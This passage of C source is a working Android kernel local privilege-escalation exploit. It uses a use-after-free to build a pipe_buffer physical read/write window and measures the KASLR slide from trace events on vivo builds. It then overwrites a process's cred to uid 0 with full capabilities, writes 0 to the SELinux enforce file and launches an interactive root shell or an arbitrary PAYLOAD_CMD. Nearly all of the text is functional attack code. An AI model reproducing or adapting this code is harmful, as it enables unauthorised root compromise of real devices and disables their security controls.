        memcpy(out, w->page + in_page, chunk);
        out += chunk;
        va += chunk;
        len -= chunk;
    }
    return 0;
}

/* Patch a linear-map VA range through the window (merged appends, one
 * re-point per page; the last byte of a page is its own 1-byte chunk). */
static int physrw_write_va(struct phys_window *w, unsigned long long va,
                           const unsigned char *data, unsigned len,
                           unsigned char *raw)
{
    while (len)
    {
        unsigned long long pa = va - g_base;
        unsigned long long page_struct = w->vmemmap + ((pa >> 12) << 6);
        unsigned in_page = (unsigned)(pa & 0xfff);
        unsigned chunk = 4096 - in_page;

        if (chunk > 4095)
            chunk = 4095;
        if (chunk > len)
            chunk = len;
        if (physrw_write_at(w, page_struct, in_page, data, chunk, raw))
            return -1;
        data += chunk;
        va += chunk;
        len -= chunk;
    }
    return 0;
}

/* kmem_cache_alloc records for this pid with bytes_req == want. */
static int physrw_scan_exact(const unsigned char *b, size_t n, int pid,
                             unsigned long long want,
                             unsigned long long *out)
{
    int cnt = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        /* kmem:kmalloc / kmem:kmalloc_node records only (ids = pid - 4):
         * the array record is a kmem:kmalloc one (kcalloc -> __kmalloc),
         * while the always-on kmem_cache_alloc event is still armed in
         * this window and shares the byte-identical layout -- a 640-byte
         * kmem_cache_alloc of ours would otherwise fake the array. */
        if (g_t_kmalloc && (u32(b, i - 8) & 0xffff) == g_t_kmalloc)
            ; /* ours */
        else if (g_t_kmalloc_node &&
                 (u32(b, i - 8) & 0xffff) == g_t_kmalloc_node)
            ; /* ours */
        else if (g_t_kmalloc || g_t_kmalloc_node)
            continue;
        if (u64(b, i + 16) != want || !is_kernel_ptr(u64(b, i + 8)))
            continue;
        if (!cnt)
            *out = u64(b, i + 8);
        cnt++;
    }
    return cnt;
}

/* order-0 page_alloc records for this pid (the magic fill page is one of
 * them; newest first -- the fill write is the last alloc in the window). */
static int physrw_scan_pfns(const unsigned char *b, size_t n, int pid,
                            unsigned long long *out, int max)
{
    unsigned long long tmp[64];
    int cnt = 0;

    for (size_t i = 16; i + 12 <= n && cnt < 64; i += 4)
    {
        unsigned long long pfn = u64(b, i);

        if (pfn >= (1ULL << 26) || (int)u32(b, i + 8) != 0 ||
            u32(b, i - 4) != (unsigned)pid ||
            (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        {
            int dup = 0;

            for (int j = 0; j < cnt; j++)
                if (tmp[j] == pfn)
                    dup = 1;
            if (!dup)
                tmp[cnt++] = pfn;
        }
    }
    {
        int take = cnt < max ? cnt : max;

        for (int j = 0; j < take; j++)
            out[j] = tmp[take - 1 - j];
    }
    return cnt < max ? cnt : max;
}

/* 1 = the kmem:kmalloc event is verifiably armed for the window (the
 * enable write took, or it was already on -- e.g. pre-armed by a ksu
 * handoff in this boot); 0 = it exists but stays off for this uid;
 * -1 = unusable (missing or inaccessible in both directions). */
static int physrw_window_armed(void)
{
    int wrc = physrw_kmalloc_events(1);
    int state = trace_event_state("kmalloc");

    if (state == 1)
        return 1;
    if (state < 0 && wrc == 0)
        return 1; /* enable accepted, state unreadable: trust the write */
    if (state < 0)
        return -1;
    return 0;
}

/*
 * pipe-physrw endgame: stage the window, identify the fill page by its
 * magic bytes, read and validate the child's real cred, patch it in place
 * (zeros over uid..securebits, full caps), restore the buffer's page, then
 * verify through the poke protocol.  Returns 0 once the child answers
 * uid 0; -1 on any failure (the caller parks -- a half-written cred must
 * not be retried blindly).
 *
 * Differences from the fake-cred path: no forged cred object, no
 * task->cred pointer swap, no refcounted sub-objects to fake -- the real
 * cred keeps its user_ns/ucounts/group_info/security pointers, so there is
 * nothing to leak or double-free and the child can exit normally.
 */
static int run_physrw_endgame(unsigned long long cred_va, int go_fd,
                              int st_fd, unsigned char *raw)
{
    struct phys_window w;
    unsigned long long pfns[16];
    unsigned char cred[256];
    unsigned self_uid = (unsigned)getuid();
    unsigned span;
    int npfn, i, found = 0, pfd[2];
    long n;

    memset(&w, 0, sizeof(w));
    w.vmemmap = PHYSRW_VMEMMAP;
    memset(cred, 0, sizeof(cred));
    for (i = 0; i < PHYSRW_FILL; i++)
        w.magic[i] = physrw_magic_at((size_t)i);

    if (G_CAP_AMB + 8 <= G_CRED_UID_OFF ||
        G_CAP_AMB + 8 - G_CRED_UID_OFF > sizeof(cred) ||
        G_CAP_INH < G_CRED_UID_OFF)
    {
        logf("[-] physrw: implausible cred geometry (uid=%#llx inh=%#llx "
             "amb=%#llx)\n", (unsigned long long)G_CRED_UID_OFF,
             (unsigned long long)G_CAP_INH,
             (unsigned long long)G_CAP_AMB);
        return -1;
    }
    span = (unsigned)(G_CAP_AMB + 8 - G_CRED_UID_OFF);

    /* Stage the pipe while the trace runs, so both the pipe_buffer array
     * (kcalloc 16 * 40 = 0x280) and the fill page (order-0 alloc) are
     * recorded on the traced cpu.  The array is allocated by pipe(2)
     * itself (alloc_pipe_info), so the window must open BEFORE the pipe
     * syscall -- and, decisively, the array's record lives in kmem:kmalloc,
     * an event no other stage enables (kcalloc -> __kmalloc fires the
     * kmalloc event, not the always-on kmem_cache_alloc one; that event
     * mismatch, not the window order, is why real-device runs scanned
     * 0 records).  Arm the kmalloc events for this window only -- and
     * verify: a refused enable would otherwise stage a window that can
     * never contain the array record (the PD2352C failure mode). */
    pin(g_cpu);
    {
        int arm = physrw_window_armed();

        if (arm < 0)
        {
            logf("[-] physrw: kmem:kmalloc unusable on this build (missing "
                 "or inaccessible); the pipe_buffer record can never be "
                 "captured -- use the fake-cred path\n");
            return -1;
        }
        if (arm == 0)
        {
            logf("[-] physrw: kmem:kmalloc stays off (enable refused for "
                 "this uid and no pre-arm found); the array record will "
                 "not be in the window -- run the ksu (fake-cred) chain "
                 "once this boot: its root handoff pre-arms the event for "
                 "a same-boot pipe-physrw run\n");
            return -1;
        }
    }
    trace_start();
    if (pipe(pfd))
    {
        logf("[-] physrw: pipe failed errno=%d\n", errno);
        trace_stop();
        physrw_kmalloc_events(0);
        return -1;
    }
    w.rfd = pfd[0];
    w.wfd = pfd[1];
    if (write(w.wfd, w.magic, PHYSRW_FILL) != PHYSRW_FILL)
    {
        logf("[-] physrw: fill write failed errno=%d\n", errno);
        trace_stop();
        physrw_kmalloc_events(0);
        return -1;
    }
    trace_stop();
    physrw_kmalloc_events(0);

    n = read_cpu(g_cpu, raw, 48u << 20);
    if (n <= 0)
    {
        logf("[-] physrw: trace read failed\n");
        return -1;
    }
    {
        int cnt = physrw_scan_exact(raw, (size_t)n, getpid(), 640, &w.bufs);
        const unsigned long long ring_sizes[] = {320, 1280, 2560};

        if (cnt != 1)
        {
            for (size_t ri = 0; ri < sizeof(ring_sizes) /
                                        sizeof(ring_sizes[0]) && cnt != 1; ri++)
            {
                cnt = physrw_scan_exact(raw, (size_t)n, getpid(),
                                         ring_sizes[ri], &w.bufs);
                if (cnt == 1)
                    logf("[!] physrw: non-default ring size %llu\n",
                         ring_sizes[ri]);
            }
        }
        if (cnt != 1)
        {
            logf("[-] physrw: pipe_buffer alloc not unique (%d records for "
                 "this pid); refusing to aim blind writes\n", cnt);
            return -1;
        }
    }
    npfn = physrw_scan_pfns(raw, (size_t)n, getpid(), pfns, 16);
    logf("[+] physrw: pipe_buffer=%#llx vmemmap=%#llx base=%#llx "
         "pfn_candidates=%d\n",
         w.bufs, w.vmemmap, g_base, npfn);
    if (!npfn || !g_base)
    {
        logf("[-] physrw: no fill-page candidates or no linear base\n");
        return -1;
    }

    /* Identify the fill page.  Every candidate is a page this pid
     * allocated, so a wrong guess only reads the wrong (valid) page --
     * the magic compare is a safe oracle for the whole window chain. */
    for (i = 0; i < npfn && !found; i++)
    {
        unsigned long long page_struct = w.vmemmap + (pfns[i] << 6);

        if (physrw_read_page(&w, page_struct, raw))
            return -1;
        if (!memcmp(w.page, w.magic, 4095))
        {
            w.fill_page = page_struct;
            found = 1;
        }
    }
    if (!found)
    {
        logf("[-] physrw: fill page not identified (magic mismatch on all "
             "candidates; vmemmap or ring signature wrong)\n");
        return -1;
    }
    logf("[+] physrw: fill page identified; window verified\n");

    /* Read the child's cred and validate every uid word before writing. */
    if (physrw_read_va(&w, cred_va + G_CRED_UID_OFF, cred, span, raw))
    {
        logf("[-] physrw: cred read through the window failed\n");
        return -1;
    }
    for (i = 0; i < 8; i++)
    {
        if (*(unsigned *)(cred + 4 * i) != self_uid)
        {
            logf("[-] physrw: cred word %d = %#x (want %u); wrong page or "
                 "wrong geometry, refusing to write\n",
                 i, *(unsigned *)(cred + 4 * i), self_uid);
            return -1;
        }
    }
    logf("[+] physrw: cred at %#llx validated (uid block = %u x8)\n",
         cred_va, self_uid);

    /* In-place patch: zeros over uid..fsgid+securebits, full caps. */
    memset(cred, 0, span);
    *(unsigned long long *)(cred + G_CAP_INH - G_CRED_UID_OFF) = G_FULLCAP;
    *(unsigned long long *)(cred + G_CAP_PERM - G_CRED_UID_OFF) = G_FULLCAP;
    *(unsigned long long *)(cred + G_CAP_EFF - G_CRED_UID_OFF) = G_FULLCAP;
    *(unsigned long long *)(cred + G_CAP_BSET - G_CRED_UID_OFF) = G_FULLCAP;
    *(unsigned long long *)(cred + G_CAP_AMB - G_CRED_UID_OFF) = G_FULLCAP;
    if (physrw_write_va(&w, cred_va + G_CRED_UID_OFF, cred, span, raw))
    {
        logf("[-] physrw: cred write through the window failed\n");
        return -1;
    }
    logf("[+] physrw: cred patched in place (zeros + %llx caps)\n",
         (unsigned long long)G_FULLCAP);

    /* Restore the fill page pointer so closing the pipe puts the page the
     * buffer actually owns (the cred page is a slab page whose refcount
     * was never taken). */
    if (physrw_word(w.bufs, w.fill_page, "win_restore", raw))
        return -1;
    close(w.wfd);
    close(w.rfd);

    {
        int cuid = -1, ceuid = -1;

        if (poke_child(go_fd, st_fd, 'P', &cuid, &ceuid) != 0 || cuid != 0)
        {
            logf("[-] physrw: cred patch not visible (uid=%d euid=%d)\n",
                 cuid, ceuid);
            return -1;
        }
        logf("[+] physrw: child uid=0 through the in-place cred patch\n");
    }
    return 0;
}

static int wait_child_main(const char *mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    logf("[wait] entry mode=%s pid=%d\n", mode, getpid());
    pin(g_cpu);
    {
        ssize_t hr;

        errno = 0;
        hr = write(4, &hello, sizeof(hello));
        logf("[wait] hello write=%zd errno=%d\n", hr, errno);
        if (hr != (ssize_t)sizeof(hello))
            _exit(130);
    }
    {
        /* Fake-cred modes: the parent cannot observe task->cred through
         * /proc (status reports real_cred), so it peeks at the child's own
         * view instead.  Every wake reports getuid/geteuid and the child
         * only proceeds to the rest of this function on 'G'. */
        int peek = !strcmp(mode, "fake") || !strcmp(mode, "diag") ||
                   !strcmp(mode, "fullshell");

        for (;;)
        {
            if (read(3, &ch, 1) != 1)
                _exit(131);
            if (!peek)
                break;
            {
                int st[2];

                st[0] = (int)syscall(SYS_getuid);
                st[1] = (int)syscall(SYS_geteuid);
                if (write(4, st, sizeof(st)) != sizeof(st))
                    _exit(132);
            }
            if (ch == 'G')
                break;
        }
    }
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    logf("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);
    if (rep.uid != 0)
    {
        rep.setuid_ret = -1;
        /* The parent's gate reads setuid_ret/reuid, so fill in what was
         * actually observed instead of leaving the memset zeros there: a
         * report of "uid=0, euid=2000, setuid=0, reuid=0" would otherwise
         * look like success. */
        rep.reuid = (int)syscall(SYS_geteuid);
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[-] child uid is not 0: cred write did not land\n");
        _exit(3);
    }

    if (!strcmp(mode, "fake") || !strcmp(mode, "diag") ||
        !strcmp(mode, "fullshell"))
    {
        /* The execve below replaces the whole environment, so the manager
         * package the App chose (IC_KSU_PKG) has to be carried across
         * explicitly for the fallback stage script; runs with PAYLOAD_CMD
         * never take the stage-script path (their App-generated script
         * carries the package baked in). */
        char pkg_env_buf[128];
        char *envp[8];
        {
            const char *pkg_env = getenv("IC_KSU_PKG");
            int env_i = 0;

            envp[env_i++] =
                (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin";
            envp[env_i++] = (char *)"HOME=/";
            envp[env_i++] = (char *)"TMPDIR=/data/local/tmp";
            envp[env_i++] = (char *)"ANDROID_DATA=/data";
            envp[env_i++] = (char *)"ANDROID_ROOT=/system";
            if (pkg_env && *pkg_env &&
                strlen(pkg_env) + sizeof("IC_KSU_PKG=") <=
                    sizeof(pkg_env_buf))
            {
                snprintf(pkg_env_buf, sizeof(pkg_env_buf), "IC_KSU_PKG=%s",
                         pkg_env);
                envp[env_i++] = pkg_env_buf;
            }
            envp[env_i] = NULL;
        }
        int st = 0;
        pid_t w;
        int fl = 0;
        int ef = 0;
        logf("[childdiag] uid=%d euid=%d\n", rep.uid, rep.euid);
        {
            int sf = open("/sys/fs/selinux/enforce", O_WRONLY);

            logf("[childdiag] open_enforce fd=%d errno=%d\n", sf, sf < 0 ? errno : 0);
            if (sf >= 0)
            {
                ssize_t sn = write(sf, "0", 1);

                logf("[childdiag] write_enforce=%zd errno=%d\n", sn, sn < 0 ? errno : 0);
                if (sn == 1)
                    fl |= 1;
                close(sf);
            }
            else
                ef = errno & 0x3f;
        }
        errno = 0;
        {
            ssize_t rw = write(4, &rep, sizeof(rep));
            int re = errno;

            logf("[childdiag] write_report=%zd errno=%d\n", rw, re);
            if (rw == (ssize_t)sizeof(rep))
                fl |= 2;
        }
        close(4);
        logf("[fake] child uid=%d euid=%d; forking worker\n",
             rep.uid, rep.euid);
        errno = 0;
        w = fork();
        logf("[fake] worker fork w=%d errno=%d\n", (int)w, errno);
        /* Small-RAM devices exhaust the page cache with the spray before the
         * handoff; copy_process then fails with ENOMEM.  We are a full-cap
         * root here, so drop caches and retry a couple of times. */
        for (int ftry = 0; w < 0 && errno == ENOMEM && ftry < 3; ftry++)
        {
            int dc = open("/proc/sys/vm/drop_caches", O_WRONLY);

            if (dc >= 0)
            {
                (void)!write(dc, "1", 1);
                close(dc);
            }
            usleep(300000);
            errno = 0;
            w = fork();
            logf("[fake] worker fork retry %d -> w=%d errno=%d\n", ftry + 1,
                 (int)w, errno);
        }
        if (w < 0)
        {
            /* copy_process can fail on a forged cred (ucounts/RLIMIT_NPROC
             * accounting).  Fall through to exec the payload directly: with
             * SELinux permissive the exec still normalizes the cred. */
            const char *pc = getenv("PAYLOAD_CMD");

            if (pc && *pc)
            {
                char *const pv[] = {(char *)"sh", (char *)"-c", (char *)pc,
                                    NULL};

                logf("[fake] fork failed; exec payload directly\n");
                execve("/system/bin/sh", pv, envp);
                logf("[-] direct payload exec failed errno=%d\n", errno);
            }
            _exit(0x40 | fl | ef);
        }
        if (w == 0)
        {
            if (!strcmp(mode, "fullshell"))
            {
                char *const av[] = {(char *)"sh", (char *)"-i", NULL};

                logf("[fullshell] uid=%d euid=%d; exec sh -i with fake-cred caps\n",
                     getuid(), geteuid());
                errno = 0;
                execve("/system/bin/sh", av, envp);
                logf("[-] fullshell exec failed errno=%d\n", errno);
                _exit(127);
            }

            const char *pc = getenv("PAYLOAD_CMD");

            if (getenv("IC_EXEC_PAYLOAD") && pc && *pc)
            {
                char *const pv[] = {(char *)"sh", (char *)"-c", (char *)pc,
                                    NULL};

                logf("[ksu] exec payload uid=%d euid=%d\n", getuid(),
                     geteuid());
                errno = 0;
                execve("/system/bin/sh", pv, envp);
                logf("[-] payload exec failed errno=%d\n", errno);
                _exit(127);
            }
            char *const av[] = {(char *)"sh",
                                (char *)"/data/local/tmp/ksu_stage.sh", NULL};

            errno = 0;
            execve("/system/bin/sh", av, envp);
            {
                int exec_errno = errno;
                int script_access = access("/data/local/tmp/ksu_stage.sh", X_OK);
                int script_errno = script_access < 0 ? errno : 0;

                logf("[childdiag] worker_exec errno=%d script_access=%d script_errno=%d\n",
                     exec_errno, script_access, script_errno);
                errno = exec_errno;
            }
            _exit(127);
        }
        if (w > 0)
            waitpid(w, &st, 0);
        logf("[fake] worker exit=%#x flags=%d errno=%d\n", st, fl, ef);
        _exit(0x40 | fl | ef | ((st & 0xff) << 8));
    }

    /*
     * Plant 1 zeroes uid+gid only; egid is still 2000.  If it stays that way
     * across execve(), cap_bprm's setgid downgrade intersects permitted with
     * the old (empty) set and the expanded bset never becomes effective.
     */
    errno = 0;
    {
        long sg = syscall(SYS_setresgid, 0, 0, 0);

        logf("[child] setresgid(0)=%ld errno=%d\n", sg, errno);
    }
    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0)
    {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    {
        /* The execve below replaces the whole environment, so the manager
         * package the App chose (IC_KSU_PKG) has to be carried across
         * explicitly for the fallback stage script; runs with PAYLOAD_CMD
         * never take the stage-script path (their App-generated script
         * carries the package baked in). */
        char pkg_env_buf[128];
        char *envp[8];
        {
            const char *pkg_env = getenv("IC_KSU_PKG");
            int env_i = 0;

            envp[env_i++] =
                (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin";
            envp[env_i++] = (char *)"HOME=/";
            envp[env_i++] = (char *)"TMPDIR=/data/local/tmp";
            envp[env_i++] = (char *)"ANDROID_DATA=/data";
            envp[env_i++] = (char *)"ANDROID_ROOT=/system";
            if (pkg_env && *pkg_env &&
                strlen(pkg_env) + sizeof("IC_KSU_PKG=") <=
                    sizeof(pkg_env_buf))
            {
                snprintf(pkg_env_buf, sizeof(pkg_env_buf), "IC_KSU_PKG=%s",
                         pkg_env);
                envp[env_i++] = pkg_env_buf;
            }
            envp[env_i] = NULL;
        }

        /* The App passes its payload command through PAYLOAD_CMD even
         * without a KSU manager (proof command, or "sh safemode.sh ; cmd"
         * when safe mode is checked).  Run it here instead of the hardcoded
         * proof so safe mode works in the shell path too. */
        {
            const char *pc = getenv("PAYLOAD_CMD");

            if (pc && *pc)
            {
                char *const pv[] = {(char *)"sh", (char *)"-c",
                                    (char *)pc, NULL};

                logf("[shell] exec payload uid=%d euid=%d\n", getuid(),
                     geteuid());
                errno = 0;
                execve("/system/bin/sh", pv, envp);
                logf("[-] payload exec failed errno=%d\n", errno);
            }
        }
        if (!strcmp(mode, "shell"))
        {
            char *const av[] = {(char *)"sh", (char *)"-i", NULL};

            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}


/* Safe probe: only fork/create a timer and read the trace, printing the real
 * allocation call site, without triggering the UAF. */
static void dump_sites(void)
{
    unsigned char *raw = malloc(48u << 20);
    if (!raw) { logf("[-] alloc failed\n"); return; }
    enable_events();
    kick_rss();
    usleep(50000);

    /* Ring expansion: the default trace ring is tiny (7 KB/CPU on this
     * build) and calibrate_base plus all later scan windows read from it
     * directly -- events cycle out before the reader drains the ring.
     * Grow the ring once, verified via read-back with a fallback ladder;
     * discover_page_types() reads the current value as "previous" and so
     * keeps the big ring through every later window.  atexit restores. */
    {
        static const int ring_sizes[] = {16384, 8192, 4096, 2048, 1024, 512};
        int ri;

        g_ring_orig = read_ring_kb();
        for (ri = 0; ri < (int)(sizeof(ring_sizes) / sizeof(ring_sizes[0])); ri++)
            if (set_ring_kb(ring_sizes[ri]))
            {
                logf("[ring] buffer_size_kb=%d (orig=%d)\n",
                     read_ring_kb(), g_ring_orig);
                break;
            }
        if (ri == (int)(sizeof(ring_sizes) / sizeof(ring_sizes[0])))
            logf("[-] ring expansion failed; continuing with default (%d)\n",
                 g_ring_orig);
        atexit(ring_restore);
    }
    if (discover_page_types(raw) != 0) { logf("[-] discover failed\n"); return; }
    logf("[sites] page_alloc=%d page_free=%d\n", g_t_page_alloc, g_t_page_free);
    prefill_timers(64);
    trace_start();
    pid_t p = fork();
    if (p == 0) {
        for (int i = 0; i < 64; i++) {
            timer_t t;
            timer_create(CLOCK_PROCESS_CPUTIME_ID, NULL, &t);
        }
        _exit(0);
    }
    waitpid(p, NULL, 0);
    trace_stop();
    long n = read_cpu(g_cpu, raw, 48u << 20);
    logf("[sites] trace bytes=%ld\n", n);
    int nt = 0, nk = 0;
    if (n > 0) {
        for (size_t i = 8; i + 32 <= (size_t)n; i += 4) {
            unsigned long long site = u64(raw, i);
            unsigned long long ptr = u64(raw, i + 8);
            unsigned long long req = u64(raw, i + 16);
            unsigned long long alc = u64(raw, i + 24);
            if (!is_kernel_ptr(ptr) || !is_kernel_ptr(site))
                continue;
            if (req == G_TIMER_ALLOC && alc == G_TIMER_ALLOC && nt < 6) {
                logf("[site] timer low=%#llx addr=%#llx\n", site & 0x1fffff, ptr);
                nt++;
            } else if (nk < 60 && req > 0) {
                logf("[rec] low=%#llx req=%#llx alloc=%#llx ptr=%#llx\n",
                     site & 0x1fffff, req, alc, ptr);
                nk++;
            }
        }
    }
    free(raw);
}

/* ---- anchor slide -------------------------------------------------------
 *
 * vivo masks /proc/kallsyms, so the KASLR slide has to be measured from the
 * trace instead.  sched_blocked_reason names the function each blocked task
 * blocked in; park tasks in syscalls whose call sites are in the per-build
 * anchor table, then match the raw ring's kernel text pointers against
 * (anchor_link + offset-from-text-trace).  Ported from the 0.11 tool, whose
 * tables are reused verbatim in anchors.h (generated by
 * core/tools/gen_anchors.py; the 16.2.11 entry comes from the Image).
 */
#include "anchors.h"

/* External symbol table (the old tool's `ic-timer syms boot.img`, the
 * PC-side tool/parse_offsets.py, or the GhostLock extractor, which also
 * appends the off.* geometry block).  Only the plan symbols matter: the
 * slide comes from the timer call site, so a table generated for any build
 * is directly usable without the anchor vote.  Format: "name=0xADDR" lines
 * plus optional "off.<field>=0xVALUE" geometry lines (ic_geo_load). */
static int read_syms_file(const char *path)
{
    FILE *f = fopen(path, "r");
    char line[256];
    int n = 0;

    if (!f)
        return 0;
    /* The build banner is no longer a family gate here: the geometry-aware
     * kernel gate in main() compares it against uname before a table-driven
     * run may proceed, which is the check that actually matters (a table
     * parsed from another kernel has link-time addresses that would turn
     * the UAF write into an arbitrary write).  Loading early only fills
     * empty slots; every consumer re-validates. */
    while (fgets(line, sizeof(line), f))
    {
        char name[128];
        unsigned long long v;

        if (sscanf(line, "%127[^=]=0x%llx", name, &v) != 2 || !v)
            continue;
        if (!strcmp(name, "__tracepoint_sys_exit"))
        {
            if (!g_tp_link)
            {
                g_tp_link = v;
                n++;
            }
        }
        else if (!strcmp(name, "selinux_state"))
        {
            if (!g_selinux_link)
            {
                g_selinux_link = v;
                n++;
            }
        }
        else if (!strcmp(name, "root_user"))
        {
            if (!g_root_user_link)
            {
                g_root_user_link = v;
                n++;
            }
        }
        else if (!strcmp(name, "init_user_ns"))
        {
            if (!g_init_user_ns_link)
            {
                g_init_user_ns_link = v;
                n++;
            }
        }
        else if (!strcmp(name, "init_ucounts"))
        {
            if (!g_init_ucounts_link)
            {
                g_init_ucounts_link = v;
                n++;
            }
        }
        else if (!strcmp(name, "init_groups"))
        {
            if (!g_init_groups_link)
            {
                g_init_groups_link = v;
                n++;
            }
        }
        else if (!strcmp(name, "init_cred"))
        {
            if (!g_init_cred_link)
            {
                g_init_cred_link = v;
                n++;
            }
        }
    }
    fclose(f);
    /* Geometry block: overrides the compiled profile constants (G_* macros
     * above) and, when the table was parsed from this kernel's image with
     * BTF available, is what lets a generic binary run here at all. */
    if (ic_geo_load(path, &g_geo) > 0)
    {
        logf("[geo] %d off.* keys (%d/%d essential) from %s\n",
             g_geo.keys, g_geo.essential, IC_GEOM_ESSENTIAL, path);
        /* Pre-seed the scan filter; detect_timer_site() still overwrites
         * this with the observed site once the trace delivers one. */
        if (g_geo.timer_site_low21)
            g_timer_site_low = g_geo.timer_site_low21;
    }
    return n;
}

static void read_build_id(char *out, size_t cap)
{
    out[0] = 0;
#if defined(__ANDROID__)
    if (!__system_property_get("ro.build.display.id", out))
        out[0] = 0;
#endif
    if (out[0])
        return;
    {
        FILE *f = fopen("/system/build.prop", "r");
        char line[256];

        if (!f)
            return;
        while (fgets(line, sizeof(line), f))
        {
            if (!strncmp(line, "ro.build.display.id=", 20))
            {
                char *nl;

                snprintf(out, cap, "%s", line + 20);
                nl = strchr(out, '\n');
                if (nl)
                    *nl = 0;
                break;
            }
        }
        fclose(f);
    }
}

static int model_match(const char *models, const char *build)
{
    const char *p = models;

    if (!models || !*models)
        return 1;
    while (p && *p)
    {
        const char *q = strchr(p, '|');
        size_t n = q ? (size_t)(q - p) : strlen(p);
        char tok[64];

        if (n < sizeof(tok))
        {
            memcpy(tok, p, n);
            tok[n] = 0;
            if (*tok && build && strstr(build, tok))
                return 1;
        }
        p = q ? q + 1 : NULL;
    }
    return 0;
}

static const struct ic_anchor_build *anchor_pick(const char *build)
{
    size_t i;

    for (i = 0; i < sizeof(ic_anchor_builds) / sizeof(ic_anchor_builds[0]); i++)
    {
        const struct ic_anchor_build *t = &ic_anchor_builds[i];

        if (t->kernel && *t->kernel)
        {
            struct utsname un;

            if (uname(&un) == 0 && !strstr(un.release, t->kernel))
                continue;
        }
        if (build && *build)
        {
            if (t->version && *t->version && !strstr(build, t->version))
                continue;
            if (!model_match(t->models, build))
                continue;
        }
        /* Unknown build id (initramfs, offline runs): fall back to the
         * kernel match; the anchor vote still has to succeed on its own. */
        return t;
    }
    return NULL;
}

static int anchor_index(const char *name)
{
    int i;

    for (i = 0; i < IC_ANCHOR_N - 4; i++)
        if (!strcmp(ic_anchor_names[i], name))
            return i;
    return -1;
}

static unsigned long long slide_from_anchors(const struct ic_anchor_build *tab,
                                             unsigned char *raw, size_t rawcap,
                                             char *text, size_t textcap)
{
    pid_t kids[10];
    int nk = 0, i, j;
    unsigned long long ln[128];
    int lnidx[128];
    int nl = 0, ncall = 0;
    unsigned long long vals[4096];
    int nv = 0;
    unsigned long long best = 0;
    unsigned cnt = 0;
    int ns = 0;

    {
        int e1 = wr(TR "/tracing_on", "0");
        int e2 = wr(TR "/events/sched/sched_blocked_reason/enable", "1");

        wr(TR "/trace", "\n");
        wr(TR "/tracing_on", "1");
        logf("[slide] blocked_reason enable=%d/%d\n", e1, e2);
    }

    for (i = 0; i < 8; i++)
    {
        pid_t p = fork();

        if (p < 0)
            break;
        if (p == 0)
        {
            if (i < 3)
            {
                int pp[2];
                char c;

                if (!pipe(pp))
                {
                    close(pp[1]);
                    (void)!read(pp[0], &c, 1);
                }
            }
            else if (i < 5)
                (void)poll(NULL, 0, 5000);
            else if (i < 7)
            {
                int e = (int)syscall(SYS_epoll_create1, 0);

                if (e >= 0)
                {
                    struct
                    {
                        uint32_t events;
                        uint64_t data;
                    } ev;

                    (void)syscall(SYS_epoll_pwait, e, &ev, 1, 5000, NULL);
                }
            }
            else
            {
                int sp[2];
                char c;

                if (!socketpair(AF_UNIX, SOCK_STREAM, 0, sp))
                    (void)!read(sp[0], &c, 1);
            }
            _exit(0);
        }
        kids[nk++] = p;
    }
    for (i = 0; i < 6; i++)
    {
        int fd;

        usleep(150000);
        fd = open("/system/build.prop", O_RDONLY | O_CLOEXEC);
        if (fd >= 0)
        {
            char b[4096];

            (void)!read(fd, b, sizeof(b));
            close(fd);
        }
    }
    for (i = 0; i < nk; i++)
    {
        kill(kids[i], SIGKILL);
        waitpid(kids[i], NULL, 0);
    }
    wr(TR "/tracing_on", "0");
    wr(TR "/events/sched/sched_blocked_reason/enable", "0");

    {
        int fd = open(TR "/trace", O_RDONLY | O_CLOEXEC);
        ssize_t n = fd >= 0 ? read(fd, text, textcap - 1) : -1;

        if (fd >= 0)
            close(fd);
        logf("[slide] text=%zd\n", n);
        if (n > 0)
            logf("[slide] head=%.300s\n", text);
        if (n <= 0)
            return 0;
        text[n] = 0;
        {
            const char *s = text, *e = text + n;

            while (s < e)
            {
                const char *q = memmem(s, (size_t)(e - s), "caller=", 7);
                char name[96];
                int k = 0, idx;
                unsigned long off;

                if (!q)
                    break;
                ncall++;
                q += 7;
                while (q < e && k < 95 && *q != '+' && *q != '/' &&
                       *q != ' ' && *q != '\n')
                    name[k++] = *q++;
                name[k] = 0;
                if (q + 3 < e && q[0] == '+' && q[1] == '0' && q[2] == 'x')
                {
                    off = (unsigned long)strtoul(q + 3, NULL, 16);
                    idx = anchor_index(name);
                    if (idx >= 0 && nl < 128)
                    {
                        unsigned long long v = tab->link[idx] + off;
                        int dup = 0;

                        for (j = 0; j < nl; j++)
                            if (ln[j] == v)
                                dup = 1;
                        if (!dup)
                        {
                            ln[nl] = v;
                            lnidx[nl] = idx;
                            nl++;
                        }
                    }
                }
                s = q;
            }
        }
    }
    logf("[slide] callers=%d matched=%d\n", ncall, nl);
    if (!nl)
        return 0;

    for (i = 0; i < 8 && nv < 4096; i++)
    {
        long n = read_cpu(i, raw, rawcap / 8);
        long k;

        for (k = 0; k + 8 <= n && nv < 4096; k += 8)
        {
            unsigned long long v;
            int dup = 0, m;

            memcpy(&v, raw + k, 8);
            if (!is_kernel_ptr(v))
                continue;
            for (m = 0; m < nv; m++)
                if (vals[m] == v)
                {
                    dup = 1;
                    break;
                }
            if (!dup)
